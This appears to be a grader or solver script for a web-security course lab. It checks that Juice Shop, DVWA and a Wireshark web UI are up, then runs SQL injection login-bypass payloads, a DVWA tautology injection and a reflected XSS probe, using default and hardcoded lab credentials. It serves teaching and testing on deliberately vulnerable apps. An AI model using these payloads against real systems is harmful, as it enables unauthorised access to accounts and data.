#!/usr/bin/env python3
"""Week 7 solver — DVWA / Juice Shop / Wireshark readiness and web-attack checks."""
import http.cookiejar
import json
import re
import socket
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request


def run(cmd, timeout=90):
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    return p.returncode, p.stdout, p.stderr


def wait_tcp(host, port, timeout=180):
    end = time.time() + timeout
    while time.time() < end:
        try:
            with socket.create_connection((host, port), timeout=2):
                return True
        except OSError:
            time.sleep(2)
    return False


def opener():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar)), jar


def fetch(op, url, data=None, headers=None, timeout=20):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with op.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), r.geturl()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), url
    except Exception as e:
        return 0, str(e), url


def token_from(html):
    m = re.search(r"name=['\"]user_token['\"]\s+value=['\"]([a-f0-9]+)['\"]", html)
    return m.group(1) if m else ""


def main():
    out = {}
    wait_tcp("juice-shop", 3000, 180)
    wait_tcp("dvwa-db", 3306, 180)
    wait_tcp("dvwa", 80, 180)
    wait_tcp("wireshark", 3000, 120)

    # Juice Shop
    op, _ = opener()
    st, body, _ = fetch(op, "http://juice-shop:3000/rest/admin/application-version")
    out["juice_shop_version_http"] = st
    try:
        out["juice_shop_version"] = json.loads(body).get("version", "")
    except Exception:
        out["juice_shop_version"] = body[:120]

    sqli_ok = False
    sqli_token_prefix = ""
    sqli_payload_used = ""
    for payload in ["' OR 1=1--", "' OR true--", "admin' OR '1'='1'--"]:
        data = json.dumps({"email": payload, "password": "x"}).encode()
        st, body, _ = fetch(
            op, "http://juice-shop:3000/rest/user/login", data=data,
            headers={"Content-Type": "application/json"},
        )
        try:
            j = json.loads(body)
        except Exception:
            j = {}
        token = (j.get("authentication") or {}).get("token") or j.get("token") or ""
        if token:
            sqli_ok = True
            sqli_token_prefix = token[:20] + "..."
            sqli_payload_used = payload
            break
    out["juice_shop_sqli_login_success"] = sqli_ok
    out["juice_shop_sqli_payload"] = sqli_payload_used
    out["juice_shop_sqli_token_prefix"] = sqli_token_prefix

    # DVWA: wait for DB readiness, setup DB, log in, exercise low-security SQLi/XSS.
    dv = {}
    op = None
    jar = None
    html = ""
    login_ok = False
    home_html = ""
    final_url = ""
    for attempt in range(8):
        op, jar = opener()
        html = ""
        for _ in range(30):
            st, html, _ = fetch(op, "http://dvwa/setup.php")
            if st == 200 and "user_token" in html and "Fatal error" not in html:
                break
            time.sleep(2)
        dv["setup_page_http"] = st
        tok = token_from(html)
        if tok:
            data = urllib.parse.urlencode(
                {"create_db": "Create / Reset Database", "user_token": tok}
            ).encode()
            fetch(op, "http://dvwa/setup.php", data=data)
            time.sleep(3)
        login_html = ""
        for _ in range(15):
            st, login_html, _ = fetch(op, "http://dvwa/login.php")
            if "user_token" in login_html and "Fatal error" not in login_html:
                break
            time.sleep(2)
        tok = token_from(login_html)
        data = urllib.parse.urlencode(
            {"username": "admin", "password": "password", "Login": "Login", "user_token": tok}
        ).encode()
        st, home_html, final_url = fetch(op, "http://dvwa/login.php", data=data)
        login_ok = (
            "Welcome to Damn Vulnerable Web Application" in home_html
            or "logout.php" in home_html
        )
        if login_ok:
            break
        time.sleep(3)
    m = re.search(r"DVWA version:\s*<em>([^<]+)</em>", html)
    dv["version"] = m.group(1).strip() if m else ""
    dv["login_success"] = login_ok
    # Set security level cookie to low (DVWA reads this cookie)
    for c in list(jar):
        if c.name == "security":
            c.value = "low"
    try:
        found = False
        for c in jar:
            if c.name == "security":
                found = True
        if not found:
            jar.set_cookie(http.cookiejar.Cookie(
                version=0, name="security", value="low", port=None, port_specified=False,
                domain="dvwa", domain_specified=False, domain_initial_dot=False,
                path="/", path_specified=True, secure=False, expires=None, discard=True,
                comment=None, comment_url=None, rest={}, rfc2109=False,
            ))
    except Exception:
        pass
    st, sqli_html, _ = fetch(
        op,
        "http://dvwa/vulnerabilities/sqli/?id=1%27+OR+%271%27%3D%271&Submit=Submit",
    )
    dv["sqli_success"] = ("First name" in sqli_html and "Surname" in sqli_html) or "Smith" in sqli_html
    st, xss_html, _ = fetch(
        op,
        "http://dvwa/vulnerabilities/xss_r/?name=" + urllib.parse.quote("<b>XSSTEST</b>"),
    )
    dv["reflected_xss_raw_html"] = "<b>XSSTEST</b>" in xss_html
    dv["sqli_page_http"] = st
    out["dvwa"] = dv

    # Wireshark auth gate
    rc, code_noauth, _ = run(
        ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}", "http://wireshark:3000/"]
    )
    rc2, code_auth, _ = run(
        ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}", "-u", "analyst:labpass", "http://wireshark:3000/"]
    )
    out["wireshark_http_no_auth"] = code_noauth.strip()
    out["wireshark_http_with_auth"] = code_auth.strip()
    print(json.dumps(out, indent=2))


if __name__ == "__main__":
    main()
